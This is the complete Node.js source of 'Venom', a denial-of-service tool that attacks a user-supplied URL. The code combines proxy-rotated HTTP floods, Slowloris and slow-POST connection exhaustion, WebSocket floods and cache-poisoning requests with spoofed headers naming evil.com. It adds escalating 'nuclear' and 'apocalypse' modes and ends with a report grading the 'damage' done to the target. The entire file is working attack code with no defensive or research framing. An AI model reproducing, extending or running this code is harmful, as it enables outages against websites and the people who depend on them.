const https = require('https');
const http = require('http');
const fs = require('fs');
const readline = require('readline');
const { URL } = require('url');
const cluster = require('cluster');
const os = require('os');
const WebSocket = require('ws');
const dns = require('dns');
const net = require('net');

class EnhancedProxyManager {
    constructor() {
        this.proxyGroups = new Map();
        this.proxyHealth = new Map();
        this.rateLimitDetected = new Map();
    }

    validateProxy(proxy, testUrl = 'http://www.google.com') {
        return new Promise((resolve) => {
            const start = Date.now();
            const options = {
                hostname: proxy.host,
                port: proxy.port,
                path: testUrl,
                method: 'HEAD',
                timeout: 10000
            };

            if (proxy.username && proxy.password) {
                options.headers = {
                    'Proxy-Authorization': 'Basic ' + Buffer.from(`${proxy.username}:${proxy.password}`).toString('base64')
                };
            }

            const req = http.request(options, (res) => {
                proxy.responseTime = Date.now() - start;
                proxy.lastSuccess = Date.now();
                proxy.successCount = (proxy.successCount || 0) + 1;
                resolve(true);
            });

            req.on('error', () => {
                proxy.failures++;
                proxy.lastFailure = Date.now();
                resolve(false);
            });

            req.on('timeout', () => {
                req.destroy();
                proxy.failures++;
                resolve(false);
            });

            req.end();
        });
    }

    getOptimalProxy(proxies, targetHost) {
        const healthyProxies = proxies.filter(p => 
            p.failures < 3 && 
            Date.now() - (p.lastSuccess || 0) < 30000
        );

        return healthyProxies
            .sort((a, b) => (a.responseTime || 9999) - (b.responseTime || 9999))
            .find(proxy => !this.rateLimitDetected.has(`${proxy.host}:${proxy.port}`));
    }

    async bulkValidateProxies(proxies) {
        console.log('Validating proxy pool...');
        const validationPromises = proxies.map(proxy => 
            this.validateProxy(proxy)
        );
        
        const results = await Promise.allSettled(validationPromises);
        const validCount = results.filter(r => r.value).length;
        console.log(`Proxy validation: ${validCount}/${proxies.length} valid`);
        return validCount;
    }

    markRateLimited(proxy) {
        const key = `${proxy.host}:${proxy.port}`;
        this.rateLimitDetected.set(key, Date.now());
        setTimeout(() => this.rateLimitDetected.delete(key), 60000);
    }
}

class AttackStrategies {
    constructor(venomInstance) {
        this.venom = venomInstance;
        this.strategies = {
            'tornado': this.tornadoFlood.bind(this),
            'avalanche': this.avalancheFlood.bind(this),
            'tsunami': this.tsunamiWave.bind(this),
            'earthquake': this.persistentHammer.bind(this)
        };
    }

    async tornadoFlood(url, config, proxies, customHeaders) {
        const burstSize = Math.min(1000, config.concurrent);
        const burstCount = Math.ceil(config.requests / burstSize);
        
        for (let i = 0; i < burstCount && this.venom.isRunning; i++) {
            const promises = [];
            for (let j = 0; j < burstSize; j++) {
                const proxy = proxies.length > 0 ? this.venom.getNextProxy() : null;
                promises.push(this.sendSmartRequest(url, config, proxy, customHeaders));
                if (j % 100 === 0) await this.microDelay(1);
            }
            await Promise.allSettled(promises);
            await this.dynamicDelay(burstSize);
        }
    }

    async avalancheFlood(url, config, proxies, customHeaders) {
        const layers = [config.concurrent, config.concurrent * 2, config.concurrent];
        
        for (const layerSize of layers) {
            const layerPromises = [];
            for (let i = 0; i < layerSize && this.venom.isRunning; i++) {
                const proxy = proxies.length > 0 ? this.venom.getNextProxy() : null;
                layerPromises.push(this.sendSmartRequest(url, config, proxy, customHeaders));
            }
            await Promise.allSettled(layerPromises);
        }
    }

    async tsunamiWave(url, config, proxies, customHeaders) {
        const waveSizes = [100, 500, 1000, 2000, 1000, 500, 100];
        
        for (const waveSize of waveSizes) {
            const wavePromises = [];
            for (let i = 0; i < waveSize && this.venom.isRunning; i++) {
                const proxy = proxies.length > 0 ? this.venom.getNextProxy() : null;
                wavePromises.push(this.sendSmartRequest(url, config, proxy, customHeaders));
            }
            await Promise.allSettled(wavePromises);
            await new Promise(resolve => setTimeout(resolve, 1000));
        }
    }

    async persistentHammer(url, config, proxies, customHeaders) {
        const hammerPromises = [];
        
        for (let i = 0; i < config.concurrent && this.venom.isRunning; i++) {
            hammerPromises.push(this.hammerWorker(url, config, proxies, customHeaders));
        }
        
        await Promise.allSettled(hammerPromises);
    }

    async hammerWorker(url, config, proxies, customHeaders) {
        while (this.venom.isRunning && this.venom.stats.totalRequests < config.requests) {
            const proxy = proxies.length > 0 ? this.venom.getNextProxy() : null;
            await this.sendSmartRequest(url, config, proxy, customHeaders);
        }
    }

    async sendSmartRequest(url, config, proxy, customHeaders) {
        const path = config.randomPaths ? this.venom.generateRandomPath() : url.pathname + url.search;
        const postData = config.method === 'POST' ? this.venom.generatePostData() : config.postData;
        
        const requestOptions = {
            hostname: url.hostname,
            port: url.port || (url.protocol === 'https:' ? 443 : 80),
            path: path,
            protocol: url.protocol,
            method: config.method,
            timeout: config.timeout,
            keepAlive: config.keepAlive,
            postData: postData,
            headers: customHeaders
        };

        try {
            const result = await this.venom.createRequest(requestOptions, proxy);
            this.venom.stats.totalRequests++;
            this.venom.stats.successful++;
            this.venom.stats.totalResponseTime += result.responseTime;
            return result;
        } catch (error) {
            this.venom.stats.totalRequests++;
            this.venom.stats.failed++;
            return null;
        }
    }

    microDelay(ms) {
        return new Promise(resolve => setTimeout(resolve, ms));
    }

    dynamicDelay(requestCount) {
        const delay = Math.max(10, 1000 - (requestCount / 10));
        return new Promise(resolve => setTimeout(resolve, delay));
    }
}

class AdvancedTechniques {
    constructor(venomInstance) {
        this.venom = venomInstance;
    }

    async startResourceExhaustion(target) {
        const url = new URL(target);
        
        // Multiple connections with slow data trickle
        for (let i = 0; i < 1000; i++) {
            this.startSlowPost(url);
            if (i % 100 === 0) await this.venom.microDelay(10);
        }
    }

    startSlowPost(url) {
        const socket = net.createConnection({
            host: url.hostname,
            port: url.port || (url.protocol === 'https:' ? 443 : 80)
        });

        const boundary = '----VenomBoundary' + Math.random();
        let sent = 0;
        const totalSize = 10 * 1024 * 1024; // 10MB

        const headers = [
            `POST ${url.pathname} HTTP/1.1\r\n`,
            `Host: ${url.hostname}\r\n`,
            `Content-Type: multipart/form-data; boundary=${boundary}\r\n`,
            `Content-Length: ${totalSize}\r\n`,
            `Connection: keep-alive\r\n\r\n`
        ];

        socket.write(headers.join(''));

        const sendChunk = () => {
            if (sent < totalSize && socket.writable) {
                const chunkSize = Math.min(1024, totalSize - sent);
                const chunk = `--${boundary}\r\nContent-Disposition: form-data; name="data${sent}"\r\n\r\n${'X'.repeat(chunkSize)}\r\n`;
                socket.write(chunk);
                sent += chunkSize;
                setTimeout(sendChunk, 1000); // Slow trickle
            } else if (socket.writable) {
                socket.write(`--${boundary}--\r\n`);
            }
        };

        socket.on('connect', () => {
            sendChunk();
        });
    }

    async startCachePoisoning(target, proxies) {
        const poisonedHeaders = [
            'X-Forwarded-Host: evil.com',
            'X-Forwarded-Proto: https',
            'X-Real-IP: 1.1.1.1',
            'X-Originating-IP: 2.2.2.2',
            'X-Remote-IP: 3.3.3.3',
            'X-Client-IP: 4.4.4.4',
            'X-Host: poisoned-cache.com'
        ];

        for (let i = 0; i < 1000; i++) {
            const proxy = proxies[Math.floor(Math.random() * proxies.length)];
            this.sendPoisonedRequest(target, poisonedHeaders, proxy);
            if (i % 100 === 0) await this.venom.microDelay(10);
        }
    }

    sendPoisonedRequest(target, poisonedHeaders, proxy) {
        const url = new URL(target);
        const customHeaders = {};
        
        poisonedHeaders.forEach(header => {
            const [key, value] = header.split(': ');
            customHeaders[key] = value;
        });

        const requestOptions = {
            hostname: url.hostname,
            port: url.port || (url.protocol === 'https:' ? 443 : 80),
            path: url.pathname + '?cache=' + Math.random(),
            protocol: url.protocol,
            method: 'GET',
            timeout: 30000,
            headers: customHeaders
        };

        this.venom.createRequest(requestOptions, proxy).catch(() => {});
    }
}

class Venom {
    constructor() {
        this.stats = {
            totalRequests: 0,
            successful: 0,
            failed: 0,
            startTime: null,
            totalResponseTime: 0,
            bytesSent: 0,
            bytesReceived: 0,
            phase: 'idle'
        };
        this.isRunning = false;
        this.proxies = [];
        this.currentProxyIndex = 0;
        this.workerStats = new Map();
        this.connectionPool = new Map();
        this.dnsCache = new Map();
        this.performanceBaseline = null;
        this.slowlorisSockets = [];
        this.websocketConnections = [];
        
        // Add the enhanced components
        this.proxyManager = new EnhancedProxyManager();
        this.attackStrategies = new AttackStrategies(this);
        this.advancedTech = new AdvancedTechniques(this);
    }

    getConnection(key, proxy = null) {
        const poolKey = proxy ? `${proxy.host}:${proxy.port}` : key;
        if (!this.connectionPool.has(poolKey)) {
            const agent = new https.Agent({
                keepAlive: true,
                maxSockets: 10000,
                maxFreeSockets: 10000,
                timeout: 120000,
                keepAliveMsecs: 30000
            });
            this.connectionPool.set(poolKey, agent);
        }
        return this.connectionPool.get(poolKey);
    }

    async resolveHost(hostname) {
        if (this.dnsCache.has(hostname)) {
            return this.dnsCache.get(hostname);
        }
        
        return new Promise((resolve) => {
            dns.lookup(hostname, { all: true }, (err, addresses) => {
                if (err || !addresses) {
                    resolve([hostname]);
                } else {
                    const ips = addresses.map(addr => addr.address);
                    this.dnsCache.set(hostname, ips);
                    resolve(ips);
                }
            });
        });
    }

    parseArgs() {
        const args = process.argv.slice(2);
        const config = {
            url: '',
            requests: 1000000000,
            concurrent: 1000,
            duration: 600,
            proxyFile: 'proxies.txt',
            initialBurst: 100000,
            burstDuration: 5,
            useCluster: true,
            workers: os.cpus().length * 2,
            timeout: 60000,
            maxRetries: 5,
            method: 'GET',
            postData: null,
            headersFile: null,
            keepAlive: true,
            pipeline: true,
            websockets: 1000,
            slowloris: true,
            randomPaths: true,
            mode: 'lethal',
            stressFirst: true,
            stressLevel: '1B'
        };

        for (let i = 0; i < args.length; i++) {
            switch (args[i]) {
                case '--url':
                    config.url = args[++i];
                    break;
                case '--requests':
                    const reqArg = args[++i].toUpperCase();
                    config.requests = this.parseNumber(reqArg);
                    break;
                case '--concurrent':
                    config.concurrent = parseInt(args[++i]);
                    break;
                case '--duration':
                    config.duration = parseInt(args[++i]);
                    break;
                case '--proxy-file':
                    config.proxyFile = args[++i];
                    break;
                case '--stress-level':
                    config.stressLevel = args[++i].toUpperCase();
                    break;
                case '--no-stress-first':
                    config.stressFirst = false;
                    break;
                case '--method':
                    config.method = args[++i].toUpperCase();
                    break;
                case '--post-data':
                    config.postData = args[++i];
                    break;
                case '--headers-file':
                    config.headersFile = args[++i];
                    break;
                case '--websockets':
                    config.websockets = parseInt(args[++i]);
                    break;
                case '--slowloris':
                    config.slowloris = true;
                    break;
                case '--random-paths':
                    config.randomPaths = true;
                    break;
                case '--mode':
                    config.mode = args[++i];
                    break;
                case '--help':
                    this.showHelp();
                    process.exit(0);
            }
        }

        this.applyMode(config);

        if (!config.url) {
            console.error('Error: URL is required');
            this.showHelp();
            process.exit(1);
        }

        return config;
    }

    parseNumber(str) {
        if (str.includes('T')) return parseInt(str) * 1e12;
        if (str.includes('B')) return parseInt(str) * 1e9;
        if (str.includes('M')) return parseInt(str) * 1e6;
        if (str.includes('K')) return parseInt(str) * 1000;
        return parseInt(str);
    }

    applyMode(config) {
        switch (config.mode) {
            case 'nuclear':
                config.concurrent = 5000;
                config.websockets = 5000;
                config.workers = os.cpus().length * 4;
                config.requests = Math.max(config.requests, 10000000000);
                break;
            case 'apocalypse':
                config.concurrent = 10000;
                config.websockets = 10000;
                config.workers = os.cpus().length * 8;
                config.requests = Math.max(config.requests, 100000000000);
                break;
        }
    }

    showHelp() {
        console.log(`
Venom - Proxy Powered Attack

Usage:
node venom.js --url https://target.com --proxy-file proxies.txt

Modes: normal, lethal, nuclear, apocalypse

Examples:
  node venom.js --url https://site.com --proxy-file proxies.txt --mode nuclear
  node venom.js --url https://site.com --proxy-file proxies.txt --stress-level 1T
        `);
    }

    formatNumber(num) {
        if (num >= 1e12) return (num / 1e12).toFixed(2) + 'T';
        if (num >= 1e9) return (num / 1e9).toFixed(2) + 'B';
        if (num >= 1e6) return (num / 1e6).toFixed(2) + 'M';
        if (num >= 1e3) return (num / 1e3).toFixed(2) + 'K';
        return num.toString();
    }

    async loadProxies(proxyFile) {
        if (!proxyFile || !fs.existsSync(proxyFile)) {
            console.log('No proxy file found. Using direct connections.');
            return;
        }

        try {
            console.log(`Loading proxies from: ${proxyFile}`);
            const content = await fs.promises.readFile(proxyFile, 'utf8');
            const lines = content.split('\n');
            
            for (const line of lines) {
                const trimmed = line.trim();
                if (trimmed && !trimmed.startsWith('#')) {
                    const parts = trimmed.split(':');
                    if (parts.length >= 2) {
                        const proxy = {
                            host: parts[0].trim(),
                            port: parseInt(parts[1].trim()),
                            username: parts[2] ? parts[2].trim() : null,
                            password: parts[3] ? parts[3].trim() : null,
                            failures: 0,
                            lastUsed: 0,
                            responseTime: 0,
                            successRate: 100
                        };
                        this.proxies.push(proxy);
                    }
                }
            }

            console.log(`Loaded ${this.formatNumber(this.proxies.length)} proxies from ${proxyFile}`);
            
        } catch (error) {
            console.log(`Error loading proxies: ${error.message}`);
        }
    }

    getNextProxy() {
        if (this.proxies.length === 0) return null;
        const proxy = this.proxies[this.currentProxyIndex % this.proxies.length];
        this.currentProxyIndex++;
        return proxy;
    }

    async loadCustomHeaders(headersFile) {
        if (!headersFile) return {};
        
        try {
            const content = await fs.promises.readFile(headersFile, 'utf8');
            const headers = {};
            content.split('\n').forEach(line => {
                const [key, value] = line.split(':').map(s => s.trim());
                if (key && value) headers[key] = value;
            });
            return headers;
        } catch (error) {
            return {};
        }
    }

    async createRequest(options, proxy = null) {
        return new Promise((resolve, reject) => {
            const startTime = Date.now();
            
            const reqOptions = {
                hostname: options.hostname,
                port: options.port,
                path: options.path,
                method: options.method,
                headers: {
                    'User-Agent': this.getRandomUserAgent(),
                    'Accept': '*/*',
                    'Accept-Language': 'en-US,en;q=0.9',
                    'Accept-Encoding': 'gzip, deflate, br',
                    'Connection': 'keep-alive',
                    'Cache-Control': 'no-cache',
                    'Pragma': 'no-cache',
                    ...options.headers
                },
                timeout: options.timeout,
                agent: this.getConnection(options.hostname, proxy),
                rejectUnauthorized: false
            };

            if (proxy) {
                reqOptions.hostname = proxy.host;
                reqOptions.port = proxy.port;
                reqOptions.path = `http://${options.hostname}:${options.port}${options.path}`;
                if (proxy.username && proxy.password) {
                    reqOptions.headers['Proxy-Authorization'] = 
                        'Basic ' + Buffer.from(`${proxy.username}:${proxy.password}`).toString('base64');
                }
            }

            const protocol = options.protocol === 'https:' ? https : http;
            const req = protocol.request(reqOptions, (res) => {
                const responseTime = Date.now() - startTime;
                res.on('data', () => {});
                res.on('end', () => {
                    resolve({
                        statusCode: res.statusCode,
                        responseTime,
                        headers: res.headers
                    });
                });
            });

            if (options.postData) {
                req.write(options.postData);
            }

            req.on('error', (error) => {
                if (proxy) proxy.failures++;
                reject(error);
            });

            req.on('timeout', () => {
                req.destroy();
                if (proxy) proxy.failures++;
                reject(new Error('Timeout'));
            });

            req.end();
        });
    }

    getRandomUserAgent() {
        const userAgents = [
            'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/119.0.0.0 Safari/537.36',
            'Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/119.0.0.0 Safari/537.36',
            'Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:109.0) Gecko/20100101 Firefox/119.0',
            'Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/119.0.0.0 Safari/537.36'
        ];
        return userAgents[Math.floor(Math.random() * userAgents.length)];
    }

    generateRandomPath() {
        const paths = ['/api/v1/users', '/products', '/search', '/images', '/docs', '/admin', '/login', '/wp-admin', '/phpmyadmin'];
        const randomQuery = `?id=${Math.random()}&cache=${Date.now()}&session=${Math.random()}`;
        return paths[Math.floor(Math.random() * paths.length)] + randomQuery;
    }

    generatePostData() {
        return JSON.stringify({
            data: 'X'.repeat(1024),
            timestamp: Date.now(),
            random: Math.random()
        });
    }

    async executeRequestBatch(url, config, batchSize, customHeaders = {}) {
        const requests = [];
        const batchStats = { successful: 0, failed: 0, totalResponseTime: 0 };

        for (let i = 0; i < batchSize; i++) {
            const proxy = this.proxies.length > 0 ? this.getNextProxy() : null;
            const path = config.randomPaths ? this.generateRandomPath() : url.pathname + url.search;
            const postData = config.method === 'POST' ? this.generatePostData() : config.postData;
            
            const requestOptions = {
                hostname: url.hostname,
                port: url.port || (url.protocol === 'https:' ? 443 : 80),
                path: path,
                protocol: url.protocol,
                method: config.method,
                timeout: config.timeout,
                keepAlive: config.keepAlive,
                postData: postData,
                headers: customHeaders
            };

            requests.push(
                this.createRequest(requestOptions, proxy)
                    .then(result => {
                        batchStats.successful++;
                        batchStats.totalResponseTime += result.responseTime;
                        return result;
                    })
                    .catch(error => {
                        batchStats.failed++;
                        return null;
                    })
            );

            if (i % 1000 === 0) {
                await new Promise(resolve => setImmediate(resolve));
            }
        }

        await Promise.all(requests);
        return batchStats;
    }

    async startWebSocketFlood(target, connections = 1000) {
        const messages = ['ping', 'subscribe', '{"type":"stress"}', 'X'.repeat(2048)];

        for (let i = 0; i < connections; i++) {
            try {
                const ws = new WebSocket(target);
                
                ws.on('open', () => {
                    const interval = setInterval(() => {
                        if (ws.readyState === WebSocket.OPEN) {
                            const msg = messages[Math.floor(Math.random() * messages.length)];
                            ws.send(msg);
                        }
                    }, 50);

                    ws.on('close', () => clearInterval(interval));
                });

                this.websocketConnections.push(ws);
            } catch (error) {}

            if (i % 100 === 0) await new Promise(resolve => setTimeout(resolve, 1));
        }
    }

    async startSlowlorisAttack(target, sockets = 2000) {
        const url = new URL(target);

        for (let i = 0; i < sockets; i++) {
            try {
                const socket = net.createConnection({
                    host: url.hostname,
                    port: url.port || (url.protocol === 'https:' ? 443 : 80)
                });

                const headers = [
                    `GET ${url.pathname} HTTP/1.1\r\n`,
                    `Host: ${url.hostname}\r\n`,
                    `User-Agent: ${this.getRandomUserAgent()}\r\n`,
                    `Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8\r\n`,
                    `Accept-Language: en-US,en;q=0.5\r\n`,
                    `Accept-Encoding: gzip, deflate\r\n`,
                    `Connection: keep-alive\r\n`,
                    `Cache-Control: no-cache\r\n`
                ];

                let headerIndex = 0;
                const sendSlowly = () => {
                    if (headerIndex < headers.length) {
                        socket.write(headers[headerIndex++]);
                        setTimeout(sendSlowly, 2000);
                    }
                };

                socket.on('connect', () => {
                    sendSlowly();
                });

                this.slowlorisSockets.push(socket);
            } catch (error) {}

            if (i % 100 === 0) await new Promise(resolve => setTimeout(resolve, 1));
        }
    }

    async startHttpFlood(url, config, customHeaders) {
        const batchSize = Math.min(500, config.concurrent);
        const totalBatches = Math.ceil(config.requests / batchSize);

        for (let batch = 0; batch < totalBatches && this.isRunning; batch++) {
            const currentBatchSize = Math.min(batchSize, config.requests - this.stats.totalRequests);
            const batchStats = await this.executeRequestBatch(url, config, currentBatchSize, customHeaders);
            
            this.stats.totalRequests += currentBatchSize;
            this.stats.successful += batchStats.successful;
            this.stats.failed += batchStats.failed;
            this.stats.totalResponseTime += batchStats.totalResponseTime;

            if (batch % 10 === 0) {
                this.updateProgress();
            }
        }
    }

    async startMultiVectorAttack(config) {
        const url = new URL(config.url);
        const customHeaders = await this.loadCustomHeaders(config.headersFile);

        const attackPromises = [];

        attackPromises.push(this.startHttpFlood(url, config, customHeaders));

        if (config.websockets > 0) {
            const wsUrl = config.url.replace('http', 'ws');
            attackPromises.push(this.startWebSocketFlood(wsUrl, config.websockets));
        }

        if (config.slowloris) {
            attackPromises.push(this.startSlowlorisAttack(config.url, config.concurrent));
        }

        await Promise.all(attackPromises);
    }

    async startStressPhase(config) {
        console.log('\nSTRESS PHASE ACTIVATED');
        
        const stressConfig = {
            ...config,
            requests: this.parseNumber(config.stressLevel),
            concurrent: Math.min(500, config.concurrent)
        };

        this.stats.phase = 'stress';
        this.stats.startTime = Date.now();
        
        const url = new URL(config.url);
        const customHeaders = await this.loadCustomHeaders(config.headersFile);
        
        await this.startHttpFlood(url, stressConfig, customHeaders);

        const totalTime = (Date.now() - this.stats.startTime) / 1000;
        const avgResponseTime = this.stats.successful > 0 ? this.stats.totalResponseTime / this.stats.successful : 0;
        const requestsPerSecond = this.stats.totalRequests / totalTime;
        const successRate = this.stats.totalRequests > 0 ? (this.stats.successful / this.stats.totalRequests) * 100 : 0;

        this.performanceBaseline = {
            avgResponseTime,
            requestsPerSecond, 
            successRate,
            totalRequests: this.stats.totalRequests
        };

        console.log('\nSTRESS PHASE COMPLETE');
        console.log(`Baseline RPS: ${this.formatNumber(requestsPerSecond)}`);
        
        return this.performanceBaseline;
    }

    updateProgress() {
        const elapsed = (Date.now() - this.stats.startTime) / 1000;
        const rps = this.stats.totalRequests / elapsed;
        const successRate = this.stats.totalRequests > 0 ? (this.stats.successful / this.stats.totalRequests) * 100 : 0;
        
        readline.cursorTo(process.stdout, 0);
        process.stdout.write(`Requests: ${this.formatNumber(this.stats.totalRequests)} | RPS: ${this.formatNumber(rps)} | OK: ${this.formatNumber(this.stats.successful)} | Proxies: ${this.proxies.length}`);
    }

    async executeAdvancedStrategy(url, config, customHeaders) {
        const strategy = config.mode === 'nuclear' ? 'tsunami' : 
                        config.mode === 'apocalypse' ? 'earthquake' : 
                        'tornado';

        console.log(`Using attack strategy: ${strategy.toUpperCase()}`);
        
        await this.attackStrategies.strategies[strategy](
            url, config, this.proxies, customHeaders
        );
    }

    microDelay(ms) {
        return new Promise(resolve => setTimeout(resolve, ms));
    }

    async startMainAttack(config, baseline) {
        console.log('\nMAIN ATTACK ACTIVATED');

        this.stats.phase = 'attack';
        this.stats.startTime = Date.now();
        
        this.stats.totalRequests = 0;
        this.stats.successful = 0;
        this.stats.failed = 0;
        this.stats.totalResponseTime = 0;

        const url = new URL(config.url);
        const customHeaders = await this.loadCustomHeaders(config.headersFile);

        // Use advanced attack strategies
        await this.executeAdvancedStrategy(url, config, customHeaders);

        // Enhanced techniques for maximum impact
        if (config.mode === 'nuclear' || config.mode === 'apocalypse') {
            await this.advancedTech.startResourceExhaustion(config.url);
            if (this.proxies.length > 0) {
                await this.advancedTech.startCachePoisoning(config.url, this.proxies);
            }
        }

        // Original multi-vector attacks
        await this.startMultiVectorAttack(config);
    }

    async run() {
        const config = this.parseArgs();
        await this.loadProxies(config.proxyFile);
        
        // Validate proxies if we have them
        if (this.proxies.length > 0) {
            await this.proxyManager.bulkValidateProxies(this.proxies);
        }
        
        const url = new URL(config.url);
        await this.resolveHost(url.hostname);

        console.log('VENOM - PROXY POWERED ATTACK');
        console.log(`Target: ${config.url}`);
        console.log(`Mode: ${config.mode}`);
        console.log(`Proxies: ${this.proxies.length}`);
        console.log(`Concurrent: ${config.concurrent}`);
        console.log(`Requests: ${this.formatNumber(config.requests)}`);
        console.log(`WebSockets: ${config.websockets}`);
        console.log(`Slowloris: ${config.slowloris ? 'ON' : 'OFF'}`);

        this.isRunning = true;

        let baseline = null;
        
        if (config.stressFirst) {
            baseline = await this.startStressPhase(config);
            await new Promise(resolve => setTimeout(resolve, 1000));
        }

        await this.startMainAttack(config, baseline);

        this.isRunning = false;
        this.generateFinalReport(config, baseline);
    }

    generateFinalReport(config, baseline) {
        const totalTime = (Date.now() - this.stats.startTime) / 1000;
        const avgResponseTime = this.stats.successful > 0 ? this.stats.totalResponseTime / this.stats.successful : 0;
        const requestsPerSecond = this.stats.totalRequests / totalTime;
        const successRate = this.stats.totalRequests > 0 ? (this.stats.successful / this.stats.totalRequests) * 100 : 0;

        console.log('\nVENOM FINAL REPORT');
        console.log(`Proxies Used: ${this.proxies.length}`);
        console.log(`Total Requests: ${this.formatNumber(this.stats.totalRequests)}`);
        console.log(`Successful: ${this.formatNumber(this.stats.successful)}`);
        console.log(`Failed: ${this.formatNumber(this.stats.failed)}`);
        console.log(`Success Rate: ${successRate.toFixed(2)}%`);
        console.log(`Attack RPS: ${this.formatNumber(requestsPerSecond)}`);
        console.log(`Avg Response: ${avgResponseTime.toFixed(2)}ms`);
        
        if (baseline) {
            const performanceImpact = ((baseline.requestsPerSecond - requestsPerSecond) / baseline.requestsPerSecond * 100);
            console.log(`Performance Degradation: ${performanceImpact.toFixed(2)}%`);
        }

        this.assessDamage(avgResponseTime, successRate, requestsPerSecond);
    }

    assessDamage(avgResponseTime, successRate, rps) {
        let damageLevel = 'MINIMAL';
        if (successRate < 30 || avgResponseTime > 10000) damageLevel = 'DESTROYED';
        else if (successRate < 60 || avgResponseTime > 5000) damageLevel = 'CRITICAL';
        else if (successRate < 80 || avgResponseTime > 2000) damageLevel = 'SERIOUS';
        else if (successRate < 90 || avgResponseTime > 1000) damageLevel = 'MODERATE';

        console.log(`DAMAGE LEVEL: ${damageLevel}`);
    }
}

process.on('SIGINT', () => {
    console.log('\nTerminating...');
    process.exit(0);
});

if (global.gc) {
    setInterval(() => global.gc(), 10000);
}

const venom = new Venom();
venom.run().catch(console.error);
